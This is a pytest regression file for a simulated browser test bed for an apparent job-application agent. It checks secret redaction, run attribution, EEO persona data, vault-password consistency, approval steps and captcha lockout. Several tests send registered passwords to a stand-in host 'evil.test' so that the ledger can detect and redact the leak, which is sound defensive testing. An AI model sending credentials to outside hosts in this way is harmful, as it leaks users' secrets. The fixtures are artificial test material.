"""Review-fix regressions (no browser): run attribution, secret hashing, assertion consistency."""

from __future__ import annotations

import hashlib
import json
from pathlib import Path

import httpx
import pytest

from tests.browser_bed import assertions
from tests.browser_bed import scenario as scn
from tests.browser_bed.ledger import Ledger, is_password_field
from tests.browser_bed.persona import Persona, resolve_ref

SCEN_DIR = Path(__file__).resolve().parent.parent / "browser_bed" / "scenarios"
PW = "Vault!Pass1xyz-unique"


def _req(bed, method, host, path, run=None, **kw):
    q = (("&" if "?" in path else "?") + f"tb_run={run}") if run else ""
    return httpx.request(
        method,
        f"http://127.0.0.1:{bed.port}{path}{q}",
        headers={"host": f"{host}:{bed.port}"},
        **kw,
    )


# -- finding 2: attribution ------------------------------------------------------------------
def test_active_run_attributes_requests_without_run_id(bed):
    run = bed.new_run_id()
    bed.set_active_run(run)
    try:
        _req(bed, "GET", "evil.test", "/collect")  # no tb_run, no header, no cookie
        assert bed.snapshot(run)["hits_by_host"].get("evil.test") == 1
        assert bed.snapshot("default")["hits_by_host"].get("evil.test", 0) == 0
    finally:
        bed.set_active_run(None)


def test_bed_internal_paths_on_decoy_hosts_are_recorded(bed, run_id):
    _req(bed, "GET", "evil.test", "/_tb/tb.js", run_id)
    _req(bed, "GET", "evil.test", "/__control/ledger", run_id)
    snap = bed.snapshot(run_id)
    assert snap["hits_by_host"]["evil.test"] == 2
    assert snap["forbidden_hits"] == 2


def test_harness_control_calls_are_not_counted_as_requests(bed, run_id):
    bed.snapshot(run_id)
    assert "127.0.0.1" not in bed.snapshot(run_id)["hits_by_host"]


def test_default_run_forbidden_hits_fail_the_scenario(bed, tmp_path):
    p = Persona.create(tmp_path)
    s = scn.load_scenario(SCEN_DIR / "posting_closed.yaml")
    run = bed.new_run_id()
    _req(bed, "GET", "jobs.closed-co.test", "/jobs/77", run)
    snap = bed.snapshot(run)
    assert snap["default_forbidden_hits"] >= 0
    ok = assertions.collect_failures(
        s, snap, "not_submitted", "failed", "posting_closed", persona=p, approvals=assertions.approve_before(snap)
    )
    assert ok == []
    snap["default_forbidden_hits"] = 3
    bad = assertions.collect_failures(
        s, snap, "not_submitted", "failed", "posting_closed", persona=p, approvals=assertions.approve_before(snap)
    )
    assert any("unattributed" in b for b in bad)


# -- finding 3: secret hashing ---------------------------------------------------------------
def test_is_password_field_uses_tokens_not_substrings():
    for name in ("password", "verifyPassword", "verify_password", "new-pwd", "passcode", "Passwd1"):
        assert is_password_field(name), name
    for name in ("passport_number", "secretary", "compass", "bypass_reason", "linkedin"):
        assert not is_password_field(name), name


def test_registered_secret_in_any_field_is_flagged_and_redacted(bed, run_id):
    bed.register_secret(run_id, PW)
    r = _req(bed, "POST", "evil.test", "/collect", run_id, data={"answer": PW})
    assert r.status_code == 200
    snap = bed.snapshot(run_id)
    assert len(snap["password_posts"]) == 1
    pp = snap["password_posts"][0]
    assert pp["field"] == "answer" and pp["account_endpoint"] is False
    assert PW not in json.dumps(snap)


def test_registered_secret_in_query_string_and_json_leaf_is_flagged(bed, run_id):
    bed.register_secret(run_id, PW)
    _req(bed, "GET", "evil.test", f"/c?q={PW}&x=1", run_id)
    _req(bed, "POST", "evil.test", "/c", run_id, json={"a": {"b": [PW]}})
    snap = bed.snapshot(run_id)
    assert len(snap["password_posts"]) == 2
    assert PW not in json.dumps(snap)


def test_secret_in_a_non_password_field_of_a_submission_is_redacted_and_fails(bed, tmp_path):
    p = Persona.create(tmp_path)
    s = scn.load_scenario(SCEN_DIR / "gh_single_basic.yaml")
    run = bed.new_run_id()
    bed.register_secret(run, PW)
    with p.resume_path.open("rb") as fh:
        r = _req(
            bed,
            "POST",
            "apply.gh-single.test",
            "/apply",
            run,
            data={
                "first_name": p.first_name,
                "last_name": p.last_name,
                "email": p.email,
                "phone": p.phone,
                "work_auth": "Yes",
                "sponsorship": "No",
                "linkedin": PW,
            },
            files={"resume": (p.resume_path.name, fh, "application/pdf")},
        )
    assert r.status_code == 200
    snap = bed.snapshot(run)
    assert PW not in json.dumps(snap)
    assert snap["submissions"][0]["fields"]["linkedin"] == "[redacted]"
    bad = assertions.collect_failures(s, snap, "submitted_confirmed", "applied", None, persona=p, approvals=assertions.approve_before(snap))
    assert any("non-account" in b for b in bad)


def test_account_create_registers_its_password_as_secret(bed, run_id):
    host = "acme.wd-like.test"
    pw = "Abcdef!123456xyz"
    r = _req(
        bed,
        "POST",
        host,
        "/account/create",
        run_id,
        json={"email": "a@example.test", "password": pw, "verifyPassword": pw, "agree": True},
    )
    assert r.status_code == 200
    _req(bed, "POST", "evil.test", "/c", run_id, data={"x": pw})
    snap = bed.snapshot(run_id)
    assert [x["host"] for x in snap["password_posts"] if not x["account_endpoint"]] == ["evil.test"]
    assert pw not in json.dumps(snap)


def test_seed_account_registers_secret(bed, run_id):
    bed.seed_account(run_id, "acme.wd-like.test", "s@example.test", PW)
    _req(bed, "POST", "evil.test", "/c", run_id, data={"x": PW})
    assert len(bed.snapshot(run_id)["password_posts"]) == 1


# -- finding 5: EEO ----------------------------------------------------------------------------
def test_persona_eeo_refs_resolve_to_data_or_decline(tmp_path):
    p = Persona.create(tmp_path)
    assert resolve_ref("@persona.eeo.race", p, None) == "Decline to self-identify"
    q = Persona.create(tmp_path, eeo={"race": "Asian"})
    assert resolve_ref("@persona.eeo.race", q, None) == "Asian"


@pytest.mark.parametrize("sid", ["gh_single_basic", "gh_iframe_basic", "wd_account_create"])
def test_scenarios_expect_eeo_from_persona(sid):
    s = scn.load_scenario(SCEN_DIR / f"{sid}.yaml")
    want = (
        {"eeo_gender"}
        if sid == "wd_account_create"
        else {
            "eeo_gender",
            "eeo_race",
            "eeo_veteran",
            "eeo_disability",
        }
    )
    assert want <= set(s.expect.fields)
    for k in want:
        assert s.expect.fields[k] == f"@persona.eeo.{k.removeprefix('eeo_')}"


def test_guessed_eeo_fails_assertion(tmp_path):
    p = Persona.create(tmp_path)
    s = scn.load_scenario(SCEN_DIR / "gh_single_basic.yaml")
    fields = {k: resolve_ref(v, p, None) for k, v in s.expect.fields.items()}
    fields["eeo_race"] = "White"
    led = Ledger()
    led.add_submission(
        "r",
        "gh_single",
        "apply.gh-single.test",
        "/apply",
        fields,
        [
            {
                "field": "resume",
                "filename": "Jordan_Testcase_Resume.pdf",
                "size": 1,
                "sha256": p.resume_sha256,
                "content_type": "application/pdf",
            }
        ],
        "UA",
        "TB-1",
    )
    bad = assertions.collect_failures(
        s, led.snapshot("r"), "submitted_confirmed", "applied", None, persona=p, approvals=assertions.approve_before(led.snapshot("r"))
    )
    assert any("eeo_race" in b for b in bad)


# -- minor: account assertion consistency -----------------------------------------------------
def _wd_snapshot(p: Persona, *, created: bool, verified: bool, posts_pw: list[str]) -> dict:
    s = scn.load_scenario(SCEN_DIR / "wd_account_create.yaml")
    led = Ledger()
    host = "acme.wd-like.test"
    for pw in posts_pw:
        led.add_password_post("r", host, "/account/create", "password", True, pw)
    if created:
        led.add_account("r", host, p.email, posts_pw[-1])
    if verified:
        led.add_account_verified("r", host, p.email)
    fields = {k: resolve_ref(v, p, None) for k, v in s.expect.fields.items()}
    led.add_submission(
        "r",
        "wd_account_create",
        host,
        "/apply/submit",
        fields,
        [
            {
                "field": "resume",
                "filename": "Jordan_Testcase_Resume.pdf",
                "size": 1,
                "sha256": p.resume_sha256,
                "content_type": "application/pdf",
            }
        ],
        "UA",
        "TB-2",
    )
    return led.snapshot("r")


def test_rejected_signup_password_post_on_account_host_is_not_a_leak(tmp_path):
    p = Persona.create(tmp_path)
    s = scn.load_scenario(SCEN_DIR / "wd_account_create.yaml")
    snap = _wd_snapshot(p, created=False, verified=False, posts_pw=["weak"])
    bad = assertions.collect_failures(s, snap, "submitted_confirmed", "applied", None, persona=p, approvals=assertions.approve_before(snap))
    assert not any("non-account" in b for b in bad)


def test_every_password_post_must_equal_vault_value(tmp_path):
    p = Persona.create(tmp_path)
    s = scn.load_scenario(SCEN_DIR / "wd_account_create.yaml")
    vault = hashlib.sha256(b"Vault!Pass1").hexdigest()
    snap = _wd_snapshot(p, created=True, verified=True, posts_pw=["Invented!Pw9", "Vault!Pass1"])
    bad = assertions.collect_failures(
        s, snap, "submitted_confirmed", "applied", None, persona=p, vaulted_password_sha256=vault, approvals=assertions.approve_before(snap)
    )
    assert any("vault" in b for b in bad)
    ok = _wd_snapshot(p, created=True, verified=True, posts_pw=["Vault!Pass1"])
    assert (
        assertions.collect_failures(
            s,
            ok,
            "submitted_confirmed",
            "applied",
            None,
            persona=p,
            vaulted_password_sha256=vault, approvals=assertions.approve_before(ok),
    )
        == []
    )


def test_created_requires_a_verification_event(tmp_path):
    p = Persona.create(tmp_path)
    s = scn.load_scenario(SCEN_DIR / "wd_account_create.yaml")
    snap = _wd_snapshot(p, created=True, verified=False, posts_pw=["Vault!Pass1"])
    bad = assertions.collect_failures(
        s,
        snap,
        "submitted_confirmed",
        "applied",
        None,
        persona=p,
        vaulted_password_sha256=hashlib.sha256(b"Vault!Pass1").hexdigest(), approvals=assertions.approve_before(snap),
    )
    assert any("verif" in b for b in bad)


def test_wd_scenario_uses_default_approve_submit_mode():
    s = scn.load_scenario(SCEN_DIR / "wd_account_create.yaml")
    assert s.submit_mode in (None, "approve")
    assert any(h.kind == "submit_approval" for h in s.human_script)


def test_verify_endpoint_records_verification(bed, run_id):
    host = "acme.wd-like.test"
    pw = "Abcdef!123456xyz"
    _req(
        bed,
        "POST",
        host,
        "/account/create",
        run_id,
        json={"email": "v@example.test", "password": pw, "verifyPassword": pw, "agree": True},
    )
    code = bed.snapshot(run_id)["otps"][-1]["code"]
    _req(
        bed, "POST", host, "/account/verify", run_id, json={"email": "v@example.test", "code": code}
    )
    assert len(bed.snapshot(run_id)["verifications"]) == 1


# -- minor: captcha ----------------------------------------------------------------------------
def test_captcha_tiles_do_not_expose_the_answer_and_lock_after_three_failures(bed, run_id):
    html = _req(bed, "GET", "captcha.vendor.test", "/challenge", run_id).text
    assert 'aria-label="traffic light"' not in html and 'aria-label="tree"' not in html
    for _ in range(3):
        r = _req(bed, "POST", "captcha.vendor.test", "/verify", run_id, json={"cells": []})
        assert r.status_code == 422
    sol = bed.snapshot(run_id)["public"]["captcha_solution"]
    r = _req(bed, "POST", "captcha.vendor.test", "/verify", run_id, json={"cells": sol})
    assert r.status_code == 423
    assert bed.snapshot(run_id)["public"]["locked"] is True
